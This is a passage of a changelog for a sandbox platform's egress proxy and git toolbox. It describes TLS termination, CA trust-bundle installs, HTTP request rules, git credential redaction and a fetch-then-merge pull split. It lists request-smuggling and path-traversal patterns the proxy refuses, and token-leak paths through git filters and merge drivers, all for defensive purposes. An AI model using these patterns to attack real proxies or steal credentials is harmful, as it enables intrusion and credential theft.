- B13-1e.1 (credential injection phase 1e, pure core, nothing calls it yet). New `src/sandfort/egress/trust_bundle.py` (no I/O, no X.509 parsing of the image bundle): `TRUST_ENV` (`SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE`, `CURL_CA_BUNDLE`, `PIP_CERT` and `GIT_SSL_CAINFO` to `/etc/sandfort/ca-bundle.pem`, `NODE_EXTRA_CA_CERTS` to `/etc/sandfort/egress-ca.pem`), `BUNDLE_SOURCE_PATHS` (the three system bundle paths in the order of design section 4.3), `build_bundle` (the image certificates first, one separating newline, then the sandbox CA; refuses an empty bundle, a bundle with no certificate block, any `PRIVATE KEY` bytes and anything over `MAX_BUNDLE_BYTES`, 4 MiB) and `trust_tar` (a 0755 `sandfort/` directory and two 0644 files owned by uid 0 with a fixed mtime, relative to `/etc`). Snapshot commit env: in `src/sandfort/drivers/docker/commit_env.py` a trust key the container added with exactly its platform path now keeps that path instead of an empty value, because an empty `SSL_CERT_FILE` makes OpenSSL clients and git drop their default store. A trust key the base image defines keeps its base value, and every other added key is still blank, including a trust variable a plain sandbox set in its own `env` to any other value (the platform file does not exist there, so its snapshot child is stored as before). `TRUST_KEYS` in the driver is a copy of `TRUST_ENV`, pinned equal by a test.
- B13-prep, proxy half (refactor, no behaviour change). The body of `EgressProxy._authenticate` (verify the `Proxy-Authorization` header, then log a v1 token accepted only because it predates the cut-over, once per sandbox) moved into `authenticate_connect` in `src/sandfort/egress/auth.py`, and `_authenticate` is a three-line delegate that passes the proxy's secret, its once-per-sandbox set, the token lifetime limit and the cut-over. `src/sandfort/egress/proxy.py` drops from 380 to 368 lines, so TLS termination (phase 1f) has room under the 380 pin, which is not raised. `_serve`, `main` and `build_proxy` stay in `proxy.py`. Tests first: `tests/test_egress_proxy_room_b13.py` pins `auth.authenticate_connect`, that `proxy.py` no longer calls `note_legacy` and is at most 371 lines; `tests/test_egress_auth_connect_b13.py` (new) checks the helper (credential, 407 details, the legacy note once per sandbox, no note without the cut-over, the lifetime limit or for a fresh token) and, through `EgressProxy.handle` on loopback, that a v1 and a v2 token still authenticate, a wrong one gets 407 and the proxy's own lifetime and cut-over reach the helper.
- B13-1g.1 (new module, nothing imports it yet, so no request is checked by it in this release). `src/sandfort/egress/http_rules.py` holds the pure HTTP rules of `docs/credential-injection-design.md` sections 4.1 and 6 for a request inside a terminated tunnel. `check_request(method, target, headers, connect_host=, connect_port=, rule=)` takes h11's bytes and answers `None` or a reason constant, with `STATUS_BY_REASON` (400 for `http_framing` and `http_target`, 403 for the rest). In order: `Content-Length` together with `Transfer-Encoding` is `http_framing`, and so is a repeated `Content-Length` in a raw header list (h11 0.16 merges a repeated equal `Content-Length` into one header, refuses differing ones and unfolds obsolete line folding, so through h11 these never reach the check: they are neutralized, not refused with 400 as design section 4.1 says, as long as the bridge re-serializes each request); an `Upgrade`, `Expect` or in-tunnel `Proxy-Authorization` header is refused; TRACE, TRACK and CONNECT are refused in any letter case whatever the rule says; the target must be origin-form or `https://` absolute-form in ASCII (`*`, authority-form and an empty target are `http_target`); exactly one `Host` header and any absolute-form authority must name the CONNECT host and port (`name_mismatch`): case-insensitive, one trailing dot ignored, IPv6 only in brackets, a port only in its canonical text (`:0443` is not 443), and a missing port equals the CONNECT port only when it is 443; then the rule's `methods` (case-sensitive) and `path_prefixes`. Paths are matched after `normalize_path`: decoded once (`%252F` stays the text `%2F`), case-sensitive, the query not matched, and `%2F`, `\` raw or as `%5C`, NUL and the other control characters, `;` raw or as `%3B`, a bad escape, a path that is not UTF-8 and a `.` or `..` segment after decoding are refused. `prefix_matches` works on a segment boundary (`/v1` matches `/v1` and `/v1/x`, not `/v10`). Each path prefix goes through `normalize_path` as well, so both sides are decoded once (`/files/my%20doc` matches a request for `/files/my%20doc/a`), and a prefix it refuses (`%2F`, `;`, a dot segment) never matches, so a rule with only such prefixes refuses every path. The `REASON_*` values are log reasons and are not in `metrics.REASON_CLASSES`. A rule without `path_prefixes` does not normalize, so an encoded slash such as GitLab's `group%2Fproject` passes there. h11 0.16 passes a request with both `Content-Length` and `Transfer-Encoding` through to its `Request` event, so this own check is what refuses it (the design's "h11 refuses these" sentence is corrected by the integration). Tests first: `tests/test_egress_http_rules_b13.py` (normalization, prefix, Host and bracket tables, refused headers and methods, target forms, absolute-form authorities, and raw requests parsed by h11) and, in `tests/test_h11_bound_b13.py`, that the installed h11 merges a repeated equal `Content-Length`, refuses differing ones and unfolds obsolete line folding.
- h11 is now a direct dependency, `h11>=0.16,<1` in `pyproject.toml` (it was installed through uvicorn and httpcore). 0.16.0 is the release that fixed CVE-2025-43859. `tests/test_h11_bound_b13.py` pins the floor and the upper bound, that the installed h11 is inside them, and that the installed h11 still hands `Content-Length` with `Transfer-Encoding` to the `Request` event, so the own check in `http_rules` cannot be dropped by accident. No migration: nothing calls the new module and the installed h11 already satisfies the bound.
- B133 (Low, round 114 review). The userinfo of a git url written after extra slashes is now stripped from audit rows and from surfaced git output. `strip_userinfo` and `redact` (`src/sandfort/toolbox/git_credentials.py`) read `scheme://user@host` only, so `https:///tok@host/r.git` (curl sends the userinfo after two or three slashes, and `git_url_policy` skips any run) kept `tok@` in the `remote` and `remote_url` audit details and in text such as `fatal: unable to access 'https:///tok@h/r.git'`. A bare user or a token written as the user was the case that reached the audit row, because a password after `scheme://` is already refused with 422 (the single-slash `https:/user:pw@host` form was not refused either, and reached the audit row with the password). Now a run of two or more slashes after any scheme, and a single slash after `http` or `https` in any letter case, are matched (wider than what git reads, on purpose, because it only over-redacts), the slash run is kept as written and only the userinfo is dropped (`https:///tok@host/r.git` becomes `https:///host/r.git`). A path with `@` (`https://host/path@v1`, `https:///host/a@b`, `host:/path@v1`), an scp-like url (`git@github.com:org/r.git`) and a sentence with a later `@` (`see http:/x and a@b`) are unchanged. A url with leading blanks (`" https://tok@host/r.git"`) is stripped too: the url fields refuse control characters only, so it reached the audit row with the token as the user (git then rejects the url, but the audit text kept it). Tests first: `tests/test_git_userinfo_slashes_b133.py`.
- B97b-0 (tests only, no behaviour change). The credentialed pull exec is no longer selected by the subcommand `pull` alone in `tests/test_toolbox_git_egress_b99.py`, `tests/test_toolbox_git_refs_r112.py` (the two FakeDriver tests), `tests/test_toolbox_git_fetch_refspec_b130.py` and `tests/test_toolbox_git_bypass_r110.py`: each takes `pull` or `fetch`, so the split of a credentialed pull into a credentialed fetch and an uncredentialed merge (B97b) does not break them. The assertions on the token, isolation, `--no-recurse-submodules`, bound url and refspec are as strong as before, and the set of collected test ids is the same. Where a split pull may add execs after the fetch, the tests pin what must not follow: no `update-ref` after the sync, and a push to a url remote is still exactly `config` then `push`.
- B123b (test refactor, no behaviour change, nothing shipped). `tests/test_toolbox_git.py` (865 lines) is split so every file stays under 400 lines. The shared fixtures and helpers (constants, `ScriptedExec`, `script`, `post_git`, `assert_token_absent`, `run_askpass` and the rest) moved unchanged to `tests/git_toolbox_support.py` (not a test module). The helper-cleanup tests moved to `tests/test_toolbox_git_cleanup_b123.py` and the secrecy and askpass-script tests to `tests/test_toolbox_git_secrecy_b123.py`. `test_toolbox_git.py` keeps the argv-composition and auth tests and re-exports every moved name (`__all__`), so the 16 modules that import from `test_toolbox_git` needed no edit. The 825 collected test ids of the git test family are the same before and after, and every moved definition is identical to the original, so no assertion was weakened.
- B97b batch A (tests only, no behaviour change, nothing shipped). The git tests that pin a credentialed pull now accept either `git pull` or `git fetch` as its credentialed exec, so the pull split of B97b (a credentialed fetch under the helper, then merge or rebase without it) can land without editing them. `tests/git_toolbox_support.py` gets `SYNC_VERBS` and `sync_requests`, which select the sync exec of an action (`push` only `push`, `pull` either `pull` or `fetch`). `tests/test_toolbox_git.py` and `tests/test_toolbox_git_r58.py` use them, and `test_toolbox_git_r58.py` lets the execs after a credentialed fetch run, as long as none carries `GIT_ASKPASS` (a `git pull` still must have none after it). The secrecy test scripts `fetch` as leaking next to `pull`. Every token, pin, refspec, isolation and askpass assertion is unchanged, and a unit test pins the selection itself. Green on today's code.
- B97b-1 (second half of B97, Medium, round 110 red team). A credentialed pull is now a credentialed fetch, then a merge or rebase with the askpass helper gone. Before, it was one `git pull` inside the helper's lifetime, so a `filter.*` smudge or process command (Git LFS sets these, so they are not refused), a merge driver or anything else git runs while it merges or rebases could ask the helper for the token, from config and an attributes file written before the call. Now `_sync` (`src/sandfort/toolbox/git.py`) runs, in this order: the remote lookup, the config listing and guard, the tracking ref delete, the helper install, `git fetch` with exactly the old pull's pins, `--no-recurse-submodules`, bound url and refspec (so the fetched commit lands in `FETCH_HEAD`), and the helper removal. Then the new `src/sandfort/toolbox/git_pull_run.py` (`merge_fetched`) does what `git pull` does after its fetch: `git symbolic-ref -q HEAD` (only a `refs/heads/<b>` target names a branch, as git's `branch_get`, so a tag named like the branch does not hide `branch.<b>.rebase` the way `--short`'s `heads/<b>` would; exit 1, no output or another target is no branch, any other failure answers 409), `git_pull.pull_mode` from the listing the guard read (`branch.<HEAD branch>.rebase` before `pull.rebase`, `pull.ff`), `git rev-parse -q --verify HEAD` (exit 1 is an unborn HEAD, which takes `FETCH_HEAD` with `git merge --no-edit --ff-only` whatever the config, git pull's pull into void, so `git init` plus a credentialed pull still works and `merge.ff=false` or a rebase mode does not stop it), both `merge-base --is-ancestor` checks when the repository sets neither a rebase key nor `pull.ff`, and `git merge --no-edit [ff]` or `git rebase [--rebase-merges]` of `FETCH_HEAD`. Every one of those execs runs under the `env -u` prefix with the hardening pins (the empty `http.proxy` pin included, also on a sandbox with an `egress_allowlist`, so the step has no network), the null global and system config, the no-op editor, the fixed exec env and no `GIT_ASKPASS`. The merge or rebase keeps the old 600 s budget, the `symbolic-ref`, `rev-parse` and `merge-base` steps read local refs and get 60 s each, so one pull's worst case is 600 s for the fetch, 240 s for the local steps and 600 s for the merge. The audit action stays `toolbox.git.pull`, a failure still reads `git pull failed: ...` (409, `exit_code` from git), the output is the fetch output followed by the merge output with the token and the sandbox's proxy url and password redacted, and a pull without a credential and every push are unchanged. A value of `pull.rebase`, `branch.<name>.rebase` or `pull.ff` git does not accept answers 422 (`INVALID_PULL_CONFIG_MESSAGE`, the value is not echoed) before the helper exists when git would refuse it whatever branch HEAD names (`pull_entries` tries a detached HEAD and each branch that has its own rebase key), and after the fetch when only the checked-out branch's own key reaches it. A diverged history with no configured choice answers git's own refusal, 409 `git pull failed: hint: You have divergent branches ... fatal: Need to specify how to reconcile divergent branches.` with `exit_code` 128, and nothing is merged (the fetch has run, as with `git pull`). On real git 2.39 merge and rebase do not read `submodule.recurse` (a merge moves the gitlink and leaves the submodule checkout alone), so no pin is added, and `fetch.writeFetchHEAD=false` does not stop the fetch from writing `FETCH_HEAD`, so a planted `FETCH_HEAD` is not merged; both are pinned by tests. `git.py` ends at 390 lines (docstrings condensed), `git_pull.py` is not edited. Not covered: a process that keeps running in the sandbox during the fetch can still read the helper (the live-process class, B13).
- B97b-2 (docs). `docs/security.md` says that a credentialed pull fetches under the helper and merges or rebases after it is removed, with git pull's choices and its divergence refusal, that `filter.*` drivers (Git LFS included), merge drivers and anything else git runs in that step no longer have the helper in reach, and that the helper's Git LFS endpoint answer is no longer reached by a pull. The route and OpenAPI texts are not changed in this round (they still say the filter runs "with the credential in reach"). The docs site is not rebuilt in this lane.
- Tests first: `tests/test_toolbox_git_pull_split_b97b.py` (FakeDriver: the exec order, argv and env of every step, each config choice, the 422 before and after the helper, only the winning rebase key parsed, divergence and one-way ancestry, a failing step, a failed fetch, redaction, an allowlisted sandbox, an uncredentialed pull and a push, the per-step timeouts, a HEAD target outside `refs/heads/`, an unborn HEAD in four configs) and `tests/test_toolbox_git_pull_split_real_b97b.py` (real host git: a smudge and a process filter and a merge driver run with no `GIT_ASKPASS` and an empty helper dir, signing stays off, `pull.rebase` `true`, `interactive` and `merges`, `pull.ff=only`, divergence, fast-forward and already up to date, a detached HEAD, an orphan branch with no config, `pull.rebase=true`, `pull.ff=false` and `merge.ff=false`, a tag named like the branch with `branch.main.rebase` `true` (rebased) and `garbage` (422), `submodule.recurse` and `fetch.writeFetchHEAD`). Of the first 48 tests, 13 passed on the wave-1 code as well (behaviour-preserving pins: the uncredentialed pull and the push, signing, the configured rebases, `pull.ff=only`, fast-forward, detached HEAD, `submodule.recurse`, `fetch.writeFetchHEAD`), 35 failed there.
- Migration (B97b). (BREAKING) On a credentialed pull, Git LFS smudge and every other `filter.*` command now run without the credential: a repository whose LFS objects live on a private endpoint that needs the token fails the pull with git's error (409) where it used to download them. Fetch the LFS objects in the sandbox with a credential you hand it yourself, or pull without LFS smudge (`GIT_LFS_SKIP_SMUDGE=1` in the sandbox env) and fetch the objects separately. A merge driver, a smudge filter or any program that relied on `GIT_ASKPASS` during a credentialed pull no longer gets it. A diverged history without `pull.rebase` or `pull.ff` is refused with git's own text, as `git pull` itself does.
- B13-1e.3 and 1e.4 (credential injection phase 1e, `docs/credential-injection-design.md` section 4.3). A sandbox created with `egress_tls` (an empty list included) now gets its per-sandbox CA in its own files before its first instruction runs. Between `driver.create` and `driver.start` the new `src/sandfort/services/egress_trust.py` (`install_trust`, `install_or_discard`) reads the image's CA bundle from the first existing path of `BUNDLE_SOURCE_PATHS` with `get_archive_with_stat` (a directory or a missing path falls through to the next, a symlink is followed one hop, relative targets against the link's directory, and a second hop, a loop or a link without a target is refused), reads at most 4 MiB plus tar overhead (the image is untrusted), releases every archive stream it opens before the next read (a link or directory stream it does not read is started for one chunk first, because `aclose` on an unstarted async generator skips the `finally` where the Docker driver closes the response), derives the CA for (secret, sandbox id, credential epoch) valid for the egress token lifetime from the install time, so never shorter than the token, and writes `/etc/sandfort/ca-bundle.pem` (the image's certificates, then the CA) and `/etc/sandfort/egress-ca.pem` with one `put_archive` at `/etc`. No exec, nothing in the system trust store, no private key in the container. The hook is `Lifecycle._after_create` (a no-op in the job handlers' plain `Lifecycle`), overridden by `MountingLifecycle`, which takes a new `trust` (`EgressTrust`: `SANDFORT_EGRESS_TLS_SECRET` and the token lifetime cap, secret hidden from repr). `SandboxService` passes it to both of its cores, the create core and the reset core, so `self._core` still has no egress re-minting. A refusal ends the create as `error` with `error_code` `start_failed` and a fixed tenant-safe reason (`the image has no CA bundle the sandbox can extend`, `the image CA bundle cannot be extended`, `this node has no egress TLS secret`, no new error code), and the created container is removed. A sandbox without `egress_tls` makes no archive call. Reset: the install runs after the new container is created and its ref recorded, before any start, so a stopped sandbox's reset leaves a created container with the files in place. The reset now also carries the `egress_credential_epoch` that `refresh_egress` raised into the row it creates from (before, it took only the env), so the CA matches the token's epoch that the proxy derives its leaves from. An install refusal after the reset create is recorded as `reset_failed` and the container removed. Resize (1e.4) installs nothing: the committed layer keeps both files, the epoch does not change, the new container's env is the row env, and a trust key the container added keeps its platform path in the resize image's `Env` (`commit_env`, round 115 1e.1). The fake driver now allows archive calls on a created instance (exec stays running-only, as in Docker) and serves a read-only image layer (new `src/sandfort/drivers/fake_image.py`): one constant certificate at `/etc/ssl/certs/ca-certificates.crt` for exact-path reads only, never in a listing, shadowed by a written file, and absent for an image whose name contains `no-ca-bundle`. The six trust variables are not added to the sandbox env in this lane (that is 1e.2, which lands only with this install). Not verified yet: pre-start archive writes under gVisor and Kata, and real image families (docker-marked checks, deferred). Tests first: `tests/test_egress_trust_install_b13.py`, `tests/test_egress_trust_reset_b13.py` (the epoch test failed before the carry: the CA was derived for epoch 0 while the token carried epoch 1), `tests/test_egress_trust_resize_b13.py`. `tests/test_egress_tls_api_r108.py` sets `egress_tls_secret` in its proxy settings so its `egress_tls` sandboxes start.
- Migration (B13-1e.3). (BREAKING) for a deployment that creates `egress_tls` sandboxes inline (not in jobs mode): the api now needs `SANDFORT_EGRESS_TLS_SECRET` for such a create, and a create without it is refused with 409 `egress TLS secret is not configured` (B13-1b.3, see the next entries) before any sandbox exists. The worker or api that resets such a sandbox needs the same secret, or the reset ends in `error` with `reset_failed`. Set `SANDFORT_EGRESS_TLS_SECRET` (at least 32 printable ASCII characters, different from `SANDFORT_EGRESS_SECRET`) in the env of the api and of every worker that resets sandboxes, never in the proxy or a sandbox env. Jobs mode now refuses an `egress_tls` create with 409 (B13-1b.3), because the job handlers' plain `Lifecycle` installs nothing. An image with none of `/etc/ssl/certs/ca-certificates.crt`, `/etc/pki/tls/certs/ca-bundle.crt` and `/etc/ssl/cert.pem` (for example a slim image without the `ca-certificates` package) cannot carry `egress_tls`: the create ends in `error` with `start_failed`, so install the package in the image. Sandboxes without `egress_tls` are unchanged.
- B13-1f (credential injection phase 1f, `docs/credential-injection-design.md` section 4.1, lands dark: no behaviour change on any deployment). The TLS bridge exists but nothing turns it on. `bridge_from(config, http_layer=None)` in the new `src/sandfort/egress/tls_bridge.py` builds a `TlsBridge` only when `SANDFORT_EGRESS_TLS_SECRET` is set and an HTTP layer is given, and `EgressProxy.from_config` passes no HTTP layer, so every proxy still answers a CONNECT to an `egress_tls` host with the round 114 403 (`host is not in the allowlist: host needs TLS termination, not available on this proxy`), whether or not the secret is set. Phase 1g turns termination on together with its request checks. What a proxy built with a bridge does (tests inject one): (1) `prepare`, before the 200, refuses with 400 when the client sent bytes after the CONNECT head (they would sit in the plain stream buffer and reach the HTTP layer as if they had been decrypted, the STARTTLS injection), and checks again after the upstream handshake. It builds the leaf context, then upgrades the upstream to TLS verified against the proxy host's roots with `check_hostname` on, the CONNECT host as SNI and name, TLS 1.2 or later and ALPN `http/1.1` only. A failed upstream handshake, or plaintext the upstream sent first, is a 502 `upstream tls failed` (reason class `upstream`, `metrics._BY_DETAIL`) and never a 200. A leaf that cannot be loaded is a 503 `tls bridge unavailable` (reason class `tls_bridge`, new in `metrics.REASON_CLASSES`, so a leaf store that refuses the private directory is not counted as `other`; `docs/operations.md` lists the class when phase 1g documents the bridge). (2) After the 200 the client's handshake uses a leaf of the sandbox CA (`tls_ca.LeafCache`) with TLS 1.2 or later and ALPN `http/1.1` only, and an SNI callback refuses an absent SNI or one that names another host. Then the HTTP layer gets both decrypted streams. Both handshakes have their own timeout (`HANDSHAKE_TIMEOUT_S` 10 s) and a bounded close (`SHUTDOWN_TIMEOUT_S` 5 s instead of asyncio's 30 s toward a silent peer), outside `admission_cap_s`, which is unchanged. A handshake that fails or is cancelled leaves the stream writer closable (`upgrade` tells the stream protocol the connection is lost), so the slot, the tunnel record and both sockets are released. (3) Guards in `src/sandfort/egress/admission.py`: `refuse_terminated`, `recheck` and `admit_target` take `bridge` (default False, today's 403) and admit a TLS host only for a v2 credential of the entry's epoch and a rule-free entry. A v1 credential keeps the round 114 403, and a rule with `methods` or `path_prefixes` gets a 403 `host is not in the allowlist: host needs HTTP rules, not available on this proxy` (class `allowlist`), because the bridge cannot enforce them. Step 11 decides the mode again from the current entry. `serve_admitted` (`src/sandfort/egress/after_admission.py`) never relays a terminated tunnel as plain bytes (a 403 if no bridge is there), keeps its one `tally.allowed`, and does not await between the 200 and the client handshake. (4) `TunnelRecord` gains `terminated: bool = False` as its last field, set at registration, and `tunnels._admitted` closes a terminated tunnel when the host is no longer a TLS host, the rule gained methods or path prefixes, or the epoch changed, as it closes a plain tunnel to a host that became one. (5) The new `src/sandfort/egress/tls_context.py` holds `server_context`, `require_sni`, `upstream_context` and `ContextCache` (an LRU of 1024 contexts reused only while the leaf cache returns the same leaf, so a reissued leaf rebuilds it). `load_leaf` is the only place a leaf key touches a file (round 114 decision Q5): one call makes a private 0700 directory under `/dev/shm` when it exists (else the temp directory), writes 0600 certificate and key files, loads them and removes both and the directory in `finally`. If the directory cannot be made it fails closed and never falls back to another path. `tls_ca.py` stays pure. `src/sandfort/egress/proxy.py` gets six lines of wiring (`tls_bridge`, the `bridge` flags) and one docstring line, and one call is written on fewer lines: 370 lines in all, under the 371 pin. Nothing is logged about a path, a header or an SNI, and the 502 detail is fixed text. Tests first: `tests/test_egress_tls_context_b13.py` (real handshakes against a client that trusts the derived CA, file modes and removal, fail-closed directory, cache, TLS 1.1 refused, SNI), `tests/test_egress_tls_bridge_b13.py` (loopback proxy with a byte-relay HTTP layer and a test upstream CA: echo through TLS, 502 for a self-signed or wrong-name upstream, 400 for pipelined plaintext with nothing sent upstream, handshake timeout, bounded close, SNI, one allow, no path, header or SNI text in any log, the reader-buffer pin) and `tests/test_egress_tunnels_terminated_b13.py` (the `_admitted` matrix over mode, token version, epoch and generation, the bridge flag in admission, the guards and policy changes through the proxy, and that `bridge_from` without an HTTP layer and `EgressProxy.from_config` with the secret build no bridge).
- B138 (tests only, no behaviour change, nothing shipped). The `*_stay_linear` tests in `tests/test_cli_sanitise_r60.py` (38 timing tests, 41 with the new one) no longer compare wall-clock time with `TIME_LIMIT_SECONDS` (2 s), which failed whenever other jobs loaded the machine (two full-suite runs and one public export). The new helper `tests/linear_time_support.py` (`assert_linear_time`) times the stage on 25000 and on 200000 characters, alternating the two sizes three times, and fails when the best time at 200000 characters is more than 24 times the best time at 25000. Linear work grows by about 8, quadratic work by about 64. The times are the CPU time of the thread (`time.thread_time`), not wall-clock time: the 25000-character sample often ends inside one scheduler slice while the 200000-character one spans many, so wall-clock timing made the ratio grow with the load (a first version failed 3 to 5 of 9 tests with thirty CPU spinners on ten cores). CPU time is not charged while the thread is descheduled, so the ratio stays near 8 under load. A floor of 5 ms keeps a nearly free stage from failing on the coarse CPU timer. It also limits what the check can see: when the 25000-character sample takes less than 5 ms, the 200000-character one is held only to 120 ms, so a quadratic cost under that passes, and above the floor only a quadratic part of about 30 percent of the small sample's time is seen (a whole-word scan at every tenth mark in `mask_queries` was about 5 percent and passed). `tests/test_linear_time_support_b138.py` pins the helper with synthetic stages (time spent descheduled passes, linear CPU work passes, quadratic CPU work fails). Checked with temporary quadratic mutants of `cli/src/sandfort_cli/sanitise_stages.py` (a rescan of the word at every mark in `_TokenTracker`, a count over all edits per edit, a join of the output per merged edit, a scan of the whole text every ten characters in `mask_queries` and in `mask_fragments`): four of the five fail (the first version also failed the scan in `mask_queries`, the rerun with CPU time and three repeats does not: that scan adds only about 5 percent, the limit above), and a mutant that triples the work (still linear) passes. The new test `test_many_numeric_anchors_in_one_word_stay_linear` (three units, `mask_fragments`) covers `_TokenTracker`, which no performance test reached. The 41 timing tests passed 3 times in a row with thirty CPU spinners on ten cores (the review's wall-clock version failed 3 to 5 of 9 under the same load). Idle they take about 23 s, against 37 s for the first version.
- B13-1b.3 (credential injection phase 1b, `docs/credential-injection-design.md` section 4.2). `_validate_create` (`src/sandfort/services/sandbox_create_rules.py`) now refuses a create whose `egress_tls` is set (an empty list included) with 409 `InvalidState` `egress TLS secret is not configured` when `SANDFORT_EGRESS_TLS_SECRET` is empty on the node that validates it. The check sits next to the proxy address and secret check, so it runs before any warm pool claim, quota reservation or row, and the refused create leaves no sandbox, no quota and no `sandbox.create` row, only the `request.denied` row that every refusal writes. In jobs mode (`SANDFORT_SANDBOX_JOBS_ENABLED`) every create with `egress_tls` is refused with 409 `egress TLS is not supported when sandboxes are created by jobs`, with or without the secret (the jobs check runs before the secret check, so an operator who sets a secret that does nothing there never meets a second, different 409), because placement does not yet tell the api which node has the secret. A create without `egress_tls` is unchanged with or without the secret, in both modes. The hosted beta creates inline, so the jobs refusal does not change it. Tests first: `tests/test_egress_tls_secret_gate_b13.py` (with the next entry's file, 23 cases failed before the change).
- B13-1e.2 (credential injection phase 1e). A sandbox created with `egress_tls` (an empty list included) now has the six trust variables in its stored env, added after the proxy variables: `SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE`, `CURL_CA_BUNDLE`, `PIP_CERT` and `GIT_SSL_CAINFO` point at `/etc/sandfort/ca-bundle.pem`, and `NODE_EXTRA_CA_CERTS` at `/etc/sandfort/egress-ca.pem`, the two files that the CA install of B13-1e.3 writes before the first start. A create that sets `egress_tls` and also names any of the six in `env` is refused with 422 and the names in `details.names`, the same shape as the reserved-name 422, and nothing is created. The same names stay allowed on a sandbox without `egress_tls`. The create audit row keeps recording the env the client sent, so it never lists the six and shows no minted value and no secret. The response env of such a sandbox does not list the six either (create, get and list): `public_env` in `src/sandfort/api/schemas/sandboxes.py` hides them when the sandbox has `egress_tls`, as it hides the proxy variables, because the platform set them and the client never did. On a sandbox without `egress_tls` the same names are the client's own and are listed (masked) as before. Tests first: `tests/test_egress_trust_env_b13.py` (the response env tests failed before the view change).
- B13-1e.5 (tests, docker-marked). New `tests/test_docker_egress_trust_b13.py` runs the CA install through the real `DockerDriver` for each isolation tier whose runtime the daemon has (`container` on runc, `gvisor` on runsc, `microvm` on kata) and for each image already present locally (never pulled): the bundle and the CA are readable by uid 1000 with mode 644 and the bundle is the image's certificates followed by the CA (`alpine:3.20`, `python:3.12-slim`), an image without a CA bundle (`debian:bookworm-slim`) is refused with the fixed message and `install_or_discard` removes the container, a symlinked first source path is resolved to its content, and a TLS server inside the sandbox on 127.0.0.1 is trusted through the six variables by python urllib (`python:3.12-slim`) while a server with a leaf from a foreign CA is not and a control run without the variables fails. The same case runs in `python:3.12`, which has curl, and there curl must trust the own server, refuse the foreign one and refuse the own one without the variables (the slim image has no curl, so no curl claim is made for it). Without a daemon, a runtime or an image a case skips. On the dev host only the runc cases with `alpine:3.20` and `debian:bookworm-slim` ran, the others skipped, so the curl half has no real-daemon run yet.
- B13-1e.3 follow-up (docs, tests). `docs/operations.md` no longer says that setting `SANDFORT_EGRESS_TLS_SECRET` on the api changes no create. It now says that the CA is installed on an inline create and on reset, lists the six trust variables, the 422 for a user env that names one, the 409 without the secret and the jobs-mode 409, and marks them BREAKING. Its `reason_class` list gains `tls_bridge` (503 `tls bridge unavailable`, added with the TLS bridge). `tests/test_egress_trust_env_b13.py` gains two tests: every class in the detail table of `sandfort.egress.metrics` is in `REASON_CLASSES`, and every `REASON_CLASSES` value is listed in the operations guide (so a reason class added later must also be listed there), and a third that the guide names the six variables and both 409 texts.
- Migration (B13-1b.3 and B13-1e.2). (BREAKING) for a client that sends `egress_tls`. First, the api must have `SANDFORT_EGRESS_TLS_SECRET` set (and every worker that resets such sandboxes), otherwise the create answers 409 `egress TLS secret is not configured`. Second, in jobs mode the create answers 409 `egress TLS is not supported when sandboxes are created by jobs`, so run the api inline for such sandboxes. Third, remove `SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE`, `CURL_CA_BUNDLE`, `PIP_CERT`, `GIT_SSL_CAINFO` and `NODE_EXTRA_CA_CERTS` from the `env` of a create that also sets `egress_tls`, because the service sets them and a create that names one answers 422. The response env of a sandbox with `egress_tls` does not list those six names (they are platform-set and hidden like the proxy variables), so do not copy an env listing from one sandbox into a create of another and expect the six to come along. Sandboxes without `egress_tls` keep their env exactly as before, and a sandbox that already exists is not changed.
- B13-1g (credential injection phase 1g, `docs/credential-injection-design.md` sections 4.1 and 6). The HTTP layer of the TLS bridge exists and the TLS secret alone now switches termination on. BREAKING for an egress proxy started with `SANDFORT_EGRESS_TLS_SECRET` only. Such a proxy no longer answers a CONNECT to an `egress_tls` host with the round 114 403. For a v2 credential of the entry's epoch it answers 200, takes the sandbox's TLS session with a leaf of the sandbox CA and checks every request inside it. A v1 credential keeps the 403. No released proxy has the secret, so no released deployment changes. Migration: keep `SANDFORT_EGRESS_TLS_SECRET` off the proxy until phase 1h is released, as `docs/operations.md` says. A proxy without it behaves exactly as in round 114, and every `egress_tls` host still gets `host is not in the allowlist: host needs TLS termination, not available on this proxy`. (1) `bridge_from` in `src/sandfort/egress/tls_bridge.py` builds a bridge whenever the TLS secret is set, with the new `src/sandfort/egress/http_bridge.py` (`serve_http`) as its HTTP layer. The phase 1f guard is gone in the same change: `refuse_terminated` admits a TLS host whatever its `methods` and `path_prefixes`, and `tunnels._mode_admitted` no longer asks for a rule-free entry. The 403 text `host needs HTTP rules, not available on this proxy` and `tunnels.rule_free` are removed. (2) `TunnelRecord` gains `tls: TlsHost | None = None` as its last field, the entry's rule for the host at registration (`PolicyEntry.tls_rule`, new in `src/sandfort/egress/policy_client.py`, is the single lookup). `tunnels._admitted` closes a terminated tunnel whose current rule differs from the recorded one, so any edit of the host's methods or path prefixes closes it within the usual propagation bound, and an unchanged rule under a new generation keeps it. (3) `serve_http` parses the sandbox side with an h11 server connection and the host side with an h11 client connection, one request at a time. Each request goes through `http_rules.check_request` against the CONNECT host, the CONNECT port and the recorded rule, so keep-alive and pipelined requests are each checked. A refusal answers inside the tunnel with `Connection: close` and closes it: 400 for `Content-Length` with `Transfer-Encoding`, a bad target (`*`, authority-form) or a head h11 cannot parse (two `Host` headers included), 403 for a `Host` header or absolute-form authority that names another host or port, an in-tunnel `Proxy-Authorization`, `Upgrade`, `Expect`, `TRACE`, `TRACK` or `CONNECT`, or a method or path outside the rule, 431 for a head over 16 KiB, and 501 for a `Transfer-Encoding` other than `chunked`. An admitted request is rebuilt: origin-form target (an absolute-form target becomes its path and query), `Host` set to the CONNECT host, hop-by-hop headers dropped (`Connection`, `Keep-Alive`, `Proxy-Connection`, `TE`, `Trailer` and the others), the sandbox's `Connection` tokens not acted on (they remove no other header), obsolete line folding and bare LF line ends gone, the body re-framed by h11, and trailers and chunk extensions dropped. The answer is relayed the same way, with 1xx, HEAD, 204 and 304 framing and HTTP/1.0 read-until-close handled by h11. An answer that ends the host's connection is sent with `Connection: close` and ends the tunnel, and an upstream that closes in the middle of a body never yields a complete answer. A 101, an answer with `Content-Length` and `Transfer-Encoding`, two differing lengths, a head over 64 KiB, or bytes the host sent that no request asked for are a 502 when nothing of an answer was sent yet, else the tunnel closes. A head must arrive within the idle timeout (at most 15 s) from its first byte, so a slow head cannot hold the tunnel, and every read and write is bounded by the idle timeout. The layer's two watch tasks (see the review fixes below) are cancelled and awaited when it ends, so cancelling the handler (a policy change) stops it. Inner refusals are log-only (`refuse sandbox=... host=... method=... reason=...`, never the target, a header or a body) with no new metric or reason class. (4) The reader-buffer check `buffered` moved to 